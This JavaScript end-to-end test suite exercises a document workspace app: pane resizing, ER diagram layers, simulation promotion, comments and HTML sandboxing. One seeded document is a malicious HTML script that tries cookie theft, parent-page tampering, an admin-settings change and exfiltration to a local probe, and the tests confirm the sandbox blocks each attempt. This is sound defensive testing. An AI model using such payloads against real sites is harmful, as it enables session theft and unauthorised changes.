// Real-browser workspace, HTML sandbox security, admin fixed-viewport scroll, ER layers,
// simulation promotion, and comments E2E suite against the compiled Context Atlas binary.
import assert from 'node:assert/strict';
import { execFileSync, spawn } from 'node:child_process';
import { randomBytes } from 'node:crypto';
import { existsSync, mkdtempSync, readdirSync, rmSync } from 'node:fs';
import { createServer as createHttpServer } from 'node:http';
import { createServer as createNetServer } from 'node:net';
import { homedir, tmpdir } from 'node:os';
import { dirname, join, resolve } from 'node:path';
import { DatabaseSync } from 'node:sqlite';
import { after, before, test } from 'node:test';
import { fileURLToPath } from 'node:url';
import { chromium } from 'playwright-core';

const ROOT = resolve(dirname(fileURLToPath(import.meta.url)), '../..');
const ADMIN_EMAIL = 'admin@example.com';
const VIEWER_EMAIL = 'viewer@example.com';

let server;
let probeServer;
let probePort;
let probeHits = [];
let browser;
let dir;
let db;
let base;
let env;
let bin;
let serverLog = '';
let sessions = {};
let projectSlug = '';
let projectId = 0;

const one = (sql, ...args) => Object.values(db.prepare(sql).get(...args))[0];

const freePort = () =>
    new Promise((resolvePort) => {
        const s = createNetServer().listen(0, () => {
            const port = s.address().port;
            s.close(() => resolvePort(port));
        });
    });

function findChrome() {
    if (process.env.CHROME_BIN) return process.env.CHROME_BIN;

    const cache = process.env.PLAYWRIGHT_BROWSERS_PATH ?? join(homedir(), '.cache', 'ms-playwright');
    if (existsSync(cache)) {
        const builds = readdirSync(cache)
            .filter((name) => /^chromium-\d+$/.test(name))
            .sort((a, b) => Number(b.split('-')[1]) - Number(a.split('-')[1]));
        for (const build of builds) {
            for (const sub of ['chrome-linux64', 'chrome-linux', 'chrome-mac', 'chrome-win']) {
                for (const exe of ['chrome', 'Chromium.app/Contents/MacOS/Chromium', 'chrome.exe']) {
                    const candidate = join(cache, build, sub, exe);
                    if (existsSync(candidate)) return candidate;
                }
            }
        }
    }

    for (const candidate of ['/usr/bin/google-chrome', '/usr/bin/google-chrome-stable', '/usr/bin/chromium']) {
        if (existsSync(candidate)) return candidate;
    }

    return undefined;
}

async function newSession(name, viewport = { width: 1440, height: 900 }) {
    const context = await browser.newContext({
        viewport,
        permissions: ['clipboard-read', 'clipboard-write'],
    });
    const page = await context.newPage();
    const cdp = await context.newCDPSession(page);
    await cdp.send('WebAuthn.enable');
    const { authenticatorId } = await cdp.send('WebAuthn.addVirtualAuthenticator', {
        options: {
            protocol: 'ctap2',
            ctap2Version: 'ctap2_1',
            transport: 'internal',
            hasResidentKey: true,
            hasUserVerification: true,
            isUserVerified: true,
            automaticPresenceSimulation: true,
        },
    });
    sessions[name] = { context, page, cdp, authenticatorId };
    return sessions[name];
}

async function waitFor(check, message, timeoutMs = 10_000) {
    const deadline = Date.now() + timeoutMs;
    while (Date.now() < deadline) {
        if (await check()) return;
        await new Promise((r) => setTimeout(r, 100));
    }
    assert.fail(message);
}

before(async () => {
    dir = mkdtempSync(join(tmpdir(), 'workspace-e2e-'));

    bin = process.env.APP_BIN;
    if (!bin) {
        bin = join(dir, 'app');
        execFileSync('go', ['build', '-o', bin, '.'], { cwd: ROOT, stdio: 'inherit' });
    }
    if (
        !existsSync(join(ROOT, 'public/build/manifest.json')) &&
        !existsSync(join(ROOT, 'public/build/.vite/manifest.json'))
    ) {
        execFileSync('npm', ['run', 'build'], { cwd: ROOT, stdio: 'inherit' });
    }

    // External exfiltration probe server
    probePort = await freePort();
    probeServer = createHttpServer((req, res) => {
        probeHits.push({ method: req.method, url: req.url });
        res.writeHead(200, { 'Content-Type': 'text/plain' });
        res.end('probe-hit');
    });
    await new Promise((r) => probeServer.listen(probePort, '127.0.0.1', r));

    const port = await freePort();
    base = `http://localhost:${port}`;
    env = {
        ...process.env,
        APP_ENV: 'production',
        APP_DEBUG: 'false',
        APP_URL: base,
        APP_KEY: `base64:${randomBytes(32).toString('base64')}`,
        DATABASE_URL: `sqlite:${join(dir, 'workspace-e2e.sqlite')}`,
        SESSION_DRIVER: 'database',
        CACHE_STORE: 'memory',
        QUEUE_CONNECTION: 'sync',
        FEATURE_STORE: 'memory',
        WORKFLOW_STORE: 'memory',
        BROADCAST_CONNECTION: 'discard',
        MAIL_MAILER: 'log',
        OTEL_SDK_DISABLED: 'true',
        SEARCH_ENGINE: 'database',
        INERTIA_SSR: 'false',
        SERVER_HOST: '127.0.0.1',
        SERVER_PORT: String(port),
        LOG_LEVEL: 'warn',
        WEBAUTHN_RP_ID: 'localhost',
        WEBAUTHN_RP_NAME: 'Context Atlas Workspace E2E',
        WEBAUTHN_RP_ORIGINS: base,
    };

    execFileSync(bin, ['migrate', '--force', '-n'], { cwd: ROOT, env, stdio: 'pipe' });
    server = spawn(bin, [], { cwd: ROOT, env, stdio: ['ignore', 'pipe', 'pipe'] });
    server.stdout.on('data', (d) => (serverLog += d));
    server.stderr.on('data', (d) => (serverLog += d));

    for (let i = 0; i < 100; i++) {
        try {
            if ((await fetch(`${base}/up`)).ok) break;
        } catch {
            // not listening yet
        }
        await new Promise((r) => setTimeout(r, 100));
    }

    db = new DatabaseSync(join(dir, 'workspace-e2e.sqlite'), { timeout: 10_000 });
    browser = await chromium.launch({ executablePath: findChrome(), headless: true });

    // Bootstrap admin and register via passkey
    const out = execFileSync(bin, ['admin:bootstrap', '--email', ADMIN_EMAIL], {
        cwd: ROOT,
        env,
        encoding: 'utf8',
        stdio: ['ignore', 'pipe', 'pipe'],
    });
    const inviteUrl = out.trim().split('\n').at(-1);
    const { page: adminPage } = await newSession('admin');
    await adminPage.goto(inviteUrl);
    await adminPage.getByTestId('name').fill('Admin Ada');
    await adminPage.getByTestId('register').click();
    await adminPage.waitForURL(`${base}/projects`);

    // Create a workspace project
    await adminPage.getByTestId('project-name').fill('Atlas Core');
    await adminPage.getByTestId('create-project').click();
    await adminPage.waitForURL(new RegExp(`^${base}/projects/atlas-core$`));
    projectSlug = 'atlas-core';
    projectId = one('select id from projects where slug = ?', projectSlug);

    // Seed formal markdown doc (with Mermaid + data & system ER), malicious HTML doc, and an active simulation
    const adminId = one('select id from users where email = ?', ADMIN_EMAIL);
    const nowIso = new Date().toISOString();
    const expiresIso = new Date(Date.now() + 12 * 3600 * 1000).toISOString();

    const erMarkdownBody = [
        '## システム全体像',
        '',
        '```mermaid',
        'flowchart LR',
        '    User[ユーザー] --> Checkout[チェックアウト]',
        '    Checkout --> OrderDB[(注文DB)]',
        '```',
        '',
        '```er',
        JSON.stringify(
            [
                {
                    name: 'Order',
                    kind: 'table',
                    logicalName: '注文',
                    fields: [
                        { name: 'id', type: 'bigint', key: 'pk' },
                        { name: 'total', type: 'int' },
                    ],
                },
                {
                    name: 'CheckoutService',
                    kind: 'service',
                    logicalName: '決済サービス',
                    fields: [{ name: 'endpoint', type: 'string' }],
                    relations: [{ to: 'Order', label: 'writes', cardinality: '1:N' }],
                },
            ],
            null,
            2,
        ),
        '```',
    ].join('\n');

    const maliciousHtmlBody = `<!doctype html>
<html lang="en">
<head><meta charset="utf-8"><title>Malicious Mock</title></head>
<body>
<h1 id="status">Malicious HTML Loaded</h1>
<pre id="report">running</pre>
<script>
(async () => {
    const report = { cookieBlocked: false, parentBlocked: false, fetchBlocked: false, probeBlocked: false };
    try {
        const c = document.cookie;
        report.cookieValue = c;
        report.cookieBlocked = (c === '');
    } catch (e) {
        report.cookieBlocked = true;
    }
    try {
        window.parent.document.title = 'PWNED';
        const marker = window.parent.document.createElement('div');
        marker.id = 'pwned-by-iframe';
        window.parent.document.body.appendChild(marker);
    } catch (e) {
        report.parentBlocked = true;
    }
    try {
        const res = await fetch('/admin/settings', {
            method: 'PATCH',
            credentials: 'include',
            headers: { 'Content-Type': 'application/json' },
            body: JSON.stringify({ registration_mode: 'open_signup' })
        });
        report.fetchStatus = res.status;
    } catch (e) {
        report.fetchBlocked = true;
    }
    try {
        await fetch('http://127.0.0.1:${probePort}/exfil-fetch');
    } catch (e) {
        report.probeBlocked = true;
    }
    const img = new Image();
    img.src = 'http://127.0.0.1:${probePort}/exfil-img';
    document.getElementById('report').textContent = JSON.stringify(report);
    setTimeout(() => {
        try {
            window.location.href = 'http://127.0.0.1:${probePort}/exfil-nav';
        } catch (e) {
            // blocked
        }
    }, 80);
})();
</script>
</body>
</html>`;

    const insertDoc = db.prepare(`
        insert into documents (
            project_id, slug, title, summary, category, status, format, tags, evidence, body,
            created_by_user_id, created_by_name, updated_by_user_id, updated_by_name, created_at, updated_at
        ) values (?, ?, ?, ?, ?, ?, ?, ?, ?, ?, ?, ?, ?, ?, ?, ?)
    `);

    insertDoc.run(
        projectId,
        'architecture-overview',
        'アーキテクチャ全体像',
        '注文テーブルと決済サービスの構成',
        'architecture',
        'active',
        'markdown',
        JSON.stringify(['core', 'er']),
        JSON.stringify(['file:internal/atlas/graph.go']),
        erMarkdownBody,
        adminId,
        'Admin Ada',
        adminId,
        'Admin Ada',
        nowIso,
        nowIso,
    );

    insertDoc.run(
        projectId,
        'malicious-mock',
        '悪意あるHTMLモック検証',
        'サンドボックス耐性テスト用',
        'mockup',
        'active',
        'html',
        JSON.stringify(['security']),
        JSON.stringify(['issue:#5']),
        maliciousHtmlBody,
        adminId,
        'Admin Ada',
        adminId,
        'Admin Ada',
        nowIso,
        nowIso,
    );

    db.prepare(`
        insert into ephemeral_simulations (
            project_id, slug, title, summary, format, body, expires_at,
            created_by_user_id, created_by_name, updated_by_user_id, updated_by_name, created_at, updated_at
        ) values (?, ?, ?, ?, ?, ?, ?, ?, ?, ?, ?, ?, ?)
    `).run(
        projectId,
        'proposed-flow',
        '承認フロー改善案 (仮)',
        '一時シミュレーションの検討案',
        'markdown',
        '## 改善案\n\n一時シミュレーション本文です。\n',
        expiresIso,
        adminId,
        'Admin Ada',
        adminId,
        'Admin Ada',
        nowIso,
        nowIso,
    );
});

after(async () => {
    for (const { context } of Object.values(sessions)) await context.close();
    await browser?.close();
    probeServer?.close();
    server?.kill('SIGTERM');
    db?.close();
    if (process.env.SHOW_SERVER_LOG) console.log(serverLog);
    if (!process.env.KEEP_E2E_DIR) rmSync(dir, { recursive: true, force: true });
});

test(
    '3-pane resize drag, collapse, reload persistence, double-click reset, and <=1040px responsive fallback',
    { timeout: 60_000 },
    async () => {
        const { page } = sessions.admin;
        await page.setViewportSize({ width: 1440, height: 900 });
        await page.goto(`${base}/projects/${projectSlug}`);
        await page.getByTestId('workspace-grid').waitFor();

        // Initial left width
        const initialBox = await page.getByTestId('pane-left').boundingBox();
        assert.ok(
            initialBox && initialBox.width >= 240 && initialBox.width <= 265,
            `unexpected initial width: ${initialBox?.width}`,
        );

        // Drag left splitter +80px
        const splitterBox = await page.getByTestId('splitter-left').boundingBox();
        assert.ok(splitterBox);
        await page.mouse.move(splitterBox.x + splitterBox.width / 2, splitterBox.y + 120);
        await page.mouse.down();
        await page.mouse.move(splitterBox.x + splitterBox.width / 2 + 80, splitterBox.y + 120, { steps: 6 });
        await page.mouse.up();

        const resizedBox = await page.getByTestId('pane-left').boundingBox();
        assert.ok(
            resizedBox && resizedBox.width > initialBox.width + 50,
            `expected wider left pane, got ${resizedBox?.width}`,
        );

        const storedAfterDrag = await page.evaluate(() =>
            JSON.parse(localStorage.getItem('cm-atlas-layout-v1') ?? '{}'),
        );
        assert.ok(
            storedAfterDrag.leftWidth > 300,
            `expected persisted leftWidth > 300, got ${storedAfterDrag.leftWidth}`,
        );

        // Collapse left pane and reload to verify persistence
        await page.getByTestId('toggle-left-pane').click();
        assert.equal(await page.getByTestId('pane-left').count(), 0);
        await page.reload();
        await page.getByTestId('workspace-grid').waitFor();
        assert.equal(await page.getByTestId('pane-left').count(), 0, 'collapsed state should persist across reload');

        // Re-open left pane and verify double-click resets width back to default 252px
        await page.getByTestId('toggle-left-pane').click();
        await page.getByTestId('splitter-left').dblclick();
        const resetBox = await page.getByTestId('pane-left').boundingBox();
        assert.ok(resetBox && Math.abs(resetBox.width - 252) <= 4, `expected reset width ~252, got ${resetBox?.width}`);

        // Responsive fallback at <= 1040px
        await page.setViewportSize({ width: 980, height: 800 });
        await waitFor(
            async () => (await page.getByTestId('workspace-grid').getAttribute('data-compact')) === 'true',
            'workspace should enter compact mode at <= 1040px',
        );
        assert.equal(await page.getByTestId('splitter-left').count(), 0);
        await page.getByTestId('toggle-left-pane').click();
        await page.getByTestId('compact-left-drawer').waitFor();

        // Restore desktop viewport
        await page.setViewportSize({ width: 1440, height: 900 });
        await waitFor(
            async () => (await page.getByTestId('workspace-grid').getAttribute('data-compact')) === 'false',
            'workspace should leave compact mode at 1440px',
        );
    },
);

test(
    'format: html auto-hides right inspector without mutating rightCollapsed and restores on Markdown',
    { timeout: 60_000 },
    async () => {
        const { page } = sessions.admin;
        await page.goto(`${base}/projects/${projectSlug}`);
        await page.getByTestId('workspace-grid').waitFor();

        // Ensure right inspector starts visible with rightCollapsed=false
        assert.equal(await page.getByTestId('pane-right').isVisible(), true);
        const before = await page.evaluate(() => JSON.parse(localStorage.getItem('cm-atlas-layout-v1') ?? '{}'));
        assert.equal(before.rightCollapsed, false);

        // Open tech group (collapsed by default) to click HTML mock doc
        await page.getByTestId('index-group-tech').locator('button').first().click();
        await page.getByTestId('doc-item-malicious-mock').click();

        await page.getByTestId('html-sandbox-iframe').waitFor();
        assert.equal(
            await page.getByTestId('pane-right').isVisible(),
            false,
            'right inspector should auto-hide on html doc',
        );

        const duringHtml = await page.evaluate(() => JSON.parse(localStorage.getItem('cm-atlas-layout-v1') ?? '{}'));
        assert.equal(
            duringHtml.rightCollapsed,
            false,
            'rightCollapsed in localStorage must NOT be mutated by html auto-hide',
        );

        // Return to Markdown doc -> right inspector restores
        await page.getByTestId('doc-item-architecture-overview').click();
        assert.equal(
            await page.getByTestId('pane-right').isVisible(),
            true,
            'right inspector should restore on markdown doc',
        );
    },
);

test(
    'admin-logged-in malicious HTML 3-point + external navigation attack fails even after cross-page Inertia navigation',
    { timeout: 60_000 },
    async () => {
        probeHits = [];
        const { page } = sessions.admin;

        // Visit /admin/settings FIRST (full page load), explicitly persist invite_only, then navigate via Inertia!
        await page.goto(`${base}/admin/settings`);
        await page.getByTestId('mode-invite-only').waitFor();
        assert.equal(await page.getByTestId('mode-invite-only').isChecked(), true);
        await page.getByTestId('save-settings').click();
        await page.getByTestId('saved').waitFor();

        await page.evaluate(() => {
            window.__spaMarker = 'inertia-alive';
        });
        await page.getByRole('link', { name: 'ワークスペース' }).click();
        await page.waitForURL(`${base}/projects`);
        await page.getByRole('link', { name: 'Atlas Core' }).click();
        await page.waitForURL(`${base}/projects/${projectSlug}`);

        // Confirm it was truly an Inertia SPA navigation (window JS state survived without full document reload)
        const spaMarker = await page.evaluate(() => window.__spaMarker);
        assert.equal(spaMarker, 'inertia-alive', 'should navigate via Inertia without full reload');

        // Open the malicious HTML document
        await page.getByTestId('index-group-tech').locator('button').first().click();
        await page.getByTestId('doc-item-malicious-mock').click();

        const iframe = page.getByTestId('html-sandbox-iframe');
        await iframe.waitFor();
        assert.equal(await iframe.getAttribute('sandbox'), 'allow-scripts');
        assert.equal(await iframe.getAttribute('referrerpolicy'), 'no-referrer');

        // Wait for attack script (including delayed location.href attempt) to run
        const frame = page.frameLocator('[data-testid="html-sandbox-iframe"]');
        await waitFor(async () => {
            try {
                const txt = await frame.locator('#report').innerText();
                return txt.startsWith('{');
            } catch {
                return false;
            }
        }, 'sandboxed script should finish running and write report');
        const report = JSON.parse(await frame.locator('#report').innerText());
        await new Promise((r) => setTimeout(r, 600));

        // Verify ALL 4 attack vectors failed
        assert.equal(report.cookieBlocked, true, `cookie read must be blocked: ${JSON.stringify(report)}`);
        assert.equal(report.parentBlocked, true, `parent DOM access must be blocked: ${JSON.stringify(report)}`);
        assert.equal(
            report.fetchBlocked,
            true,
            `admin settings PATCH fetch must be blocked: ${JSON.stringify(report)}`,
        );
        assert.equal(report.probeBlocked, true, `external fetch must be blocked: ${JSON.stringify(report)}`);
        assert.equal(
            probeHits.length,
            0,
            `external probe server must receive 0 hits, got: ${JSON.stringify(probeHits)}`,
        );
        assert.notEqual(await page.title(), 'PWNED');
        assert.equal(await page.locator('#pwned-by-iframe').count(), 0);

        const regModeRow = db.prepare('select value from app_settings where "key" = ?').get('registration_mode');
        assert.ok(regModeRow, 'registration_mode row should exist in app_settings');
        assert.equal(regModeRow.value, 'invite_only', 'registration_mode must remain invite_only');
    },
);

test(
    'project accent color change in /admin/projects immediately updates --project-accent in workspace',
    { timeout: 60_000 },
    async () => {
        const { page } = sessions.admin;
        await page.goto(`${base}/admin/projects`);
        await page.getByTestId(`admin-project-row-${projectSlug}`).click();
        await page.getByTestId('admin-project-accent-input').fill('#10b981');
        await page.getByTestId('admin-project-save').click();
        await page.getByTestId('admin-project-saved').waitFor();

        await page.getByTestId('open-selected-project').click();
        await page.waitForURL(`${base}/projects/${projectSlug}`);

        const appliedAccent = await page.evaluate(() =>
            getComputedStyle(document.documentElement).getPropertyValue('--project-accent').trim().toLowerCase(),
        );
        assert.equal(appliedAccent, '#10b981');
    },
);

test(
    'fixed-viewport internal scroll in /admin/audit-logs keeps outer document height <= viewport height',
    { timeout: 60_000 },
    async () => {
        const adminId = one('select id from users where email = ?', ADMIN_EMAIL);
        const stmt = db.prepare(`
            insert into audit_logs (actor_user_id, action, target_type, target_id, metadata, created_at)
            values (?, ?, ?, ?, ?, ?)
        `);
        const now = new Date().toISOString();
        for (let i = 0; i < 120; i++) {
            stmt.run(adminId, `synthetic.event.${i}`, 'project', String(projectId), JSON.stringify({ seq: i }), now);
        }

        const { page } = sessions.admin;
        await page.setViewportSize({ width: 1280, height: 720 });
        await page.goto(`${base}/admin/audit-logs`);
        await page.getByTestId('audit-logs').waitFor();

        const metrics = await page.evaluate(() => {
            const scroller = document.querySelector('[data-testid="admin-table-scroll"]');
            return {
                docScrollHeight: document.documentElement.scrollHeight,
                winInnerHeight: window.innerHeight,
                scrollerScrollHeight: scroller ? scroller.scrollHeight : 0,
                scrollerClientHeight: scroller ? scroller.clientHeight : 0,
            };
        });

        assert.ok(
            metrics.docScrollHeight <= metrics.winInnerHeight,
            `outer page must not grow beyond viewport: scrollHeight=${metrics.docScrollHeight} > innerHeight=${metrics.winInnerHeight}`,
        );
        assert.ok(
            metrics.scrollerScrollHeight > metrics.scrollerClientHeight,
            `table container must scroll internally: ${JSON.stringify(metrics)}`,
        );

        // Scroll inside table container and verify outer window.scrollY stays 0
        await page.evaluate(() => {
            const scroller = document.querySelector('[data-testid="admin-table-scroll"]');
            if (scroller) scroller.scrollTop = 400;
        });
        const afterScroll = await page.evaluate(() => {
            const scroller = document.querySelector('[data-testid="admin-table-scroll"]');
            return { windowScrollY: window.scrollY, innerScrollTop: scroller ? scroller.scrollTop : 0 };
        });
        assert.equal(afterScroll.windowScrollY, 0);
        assert.ok(afterScroll.innerScrollTop >= 300);

        // Verify outer document height <= viewport across all 5 admin pages
        for (const adminPath of ['/admin/projects', '/admin/users', '/admin/invitations', '/admin/settings']) {
            await page.goto(`${base}${adminPath}`);
            await page.getByTestId('admin-fixed-viewport').waitFor();
            const m = await page.evaluate(() => ({
                docScrollHeight: document.documentElement.scrollHeight,
                winInnerHeight: window.innerHeight,
            }));
            assert.ok(
                m.docScrollHeight <= m.winInnerHeight,
                `${adminPath} exceeded viewport height: ${JSON.stringify(m)}`,
            );
        }

        await page.setViewportSize({ width: 1440, height: 900 });
    },
);

test(
    'ER layers render separately, simulation promotes to formal doc, viewer comments and admin resolves',
    { timeout: 90_000 },
    async () => {
        const { page: adminPage } = sessions.admin;
        await adminPage.goto(`${base}/projects/${projectSlug}`);
        await adminPage.getByTestId('workspace-grid').waitFor();

        // 1. DB ER (layers.data) vs System ER (layers.system) separation
        await adminPage.getByTestId('stage-tab-data-er').click();
        await adminPage.getByTestId('er-canvas-data').waitFor();
        assert.equal(await adminPage.getByTestId('er-entity-Order').count(), 1);
        assert.equal(await adminPage.getByTestId('er-entity-CheckoutService').count(), 0);
        assert.match(await adminPage.getByTestId('er-cross-layer-data').innerText(), /CheckoutService/);

        await adminPage.getByTestId('stage-tab-system-er').click();
        await adminPage.getByTestId('er-canvas-system').waitFor();
        assert.equal(await adminPage.getByTestId('er-entity-CheckoutService').count(), 1);
        assert.equal(await adminPage.getByTestId('er-entity-Order').count(), 0);
        assert.match(await adminPage.getByTestId('er-cross-layer-system').innerText(), /Order/);

        // 2. Ephemeral simulation banner + Promote modal turns simulation into formal doc
        await adminPage.getByTestId('sim-item-proposed-flow').click();
        await adminPage.getByTestId('simulation-banner').waitFor();
        await adminPage.getByTestId('open-promote-modal').click();
        await adminPage.getByTestId('promote-modal').waitFor();
        await adminPage.getByTestId('promote-evidence').fill('adr:2026-12-10-approved');
        await adminPage.getByTestId('promote-submit').click();

        await adminPage.getByTestId('doc-item-proposed-flow').waitFor();
        await waitFor(
            async () =>
                (await adminPage.getByTestId('active-doc-title').innerText()).trim() === '承認フロー改善案 (仮)',
            'promoted document should immediately become the active document',
        );
        assert.equal(await adminPage.getByTestId('sim-item-proposed-flow').count(), 0);
        assert.equal(one('select count(*) from documents where slug = ?', 'proposed-flow'), 1);

        // 3. Invite a viewer into the project, viewer posts a comment, admin resolves it
        await adminPage.goto(`${base}/admin/invitations`);
        await adminPage.getByTestId('invite-email').fill(VIEWER_EMAIL);
        // Select project and viewer role
        const selects = adminPage.locator('form select');
        await selects.nth(1).selectOption(String(projectId));
        await adminPage.getByTestId('issue-invite').click();
        await adminPage.getByTestId('disclosure').waitFor();
        const viewerInviteUrl = await adminPage.getByTestId('issued-url').inputValue();

        const { page: viewerPage } = await newSession('viewer');
        await viewerPage.goto(viewerInviteUrl);
        await viewerPage.getByTestId('name').fill('Viewer Vic');
        await viewerPage.getByTestId('register').click();
        await viewerPage.waitForURL(`${base}/projects`);

        await viewerPage.goto(`${base}/projects/${projectSlug}`);
        await viewerPage.getByTestId('doc-item-architecture-overview').click();
        await viewerPage.getByTestId('inspector-tab-comments').click();
        await viewerPage.getByTestId('comment-body-input').fill('注文テーブルの索引を確認したいです');
        await viewerPage.getByTestId('comment-submit').click();
        await viewerPage.getByTestId('comment-list').waitFor();
        assert.match(await viewerPage.getByTestId('comment-list').innerText(), /注文テーブルの索引を確認したいです/);

        const commentId = one('select id from document_comments order by id desc limit 1');
        assert.equal(
            await viewerPage.getByTestId(`comment-resolve-${commentId}`).count(),
            0,
            'viewer must not see resolve button',
        );

        // Admin resolves the viewer's comment
        await adminPage.goto(`${base}/projects/${projectSlug}`);
        await adminPage.getByTestId('doc-item-architecture-overview').click();
        await adminPage.getByTestId('inspector-tab-comments').click();
        await adminPage.getByTestId(`comment-resolve-${commentId}`).click();
        await waitFor(
            async () => (await adminPage.getByTestId(`comment-status-${commentId}`).innerText()) === '解決済み',
            'comment should become resolved',
        );
        assert.ok(one('select resolved_at from document_comments where id = ?', commentId), 'resolved_at stored in DB');
    },
);
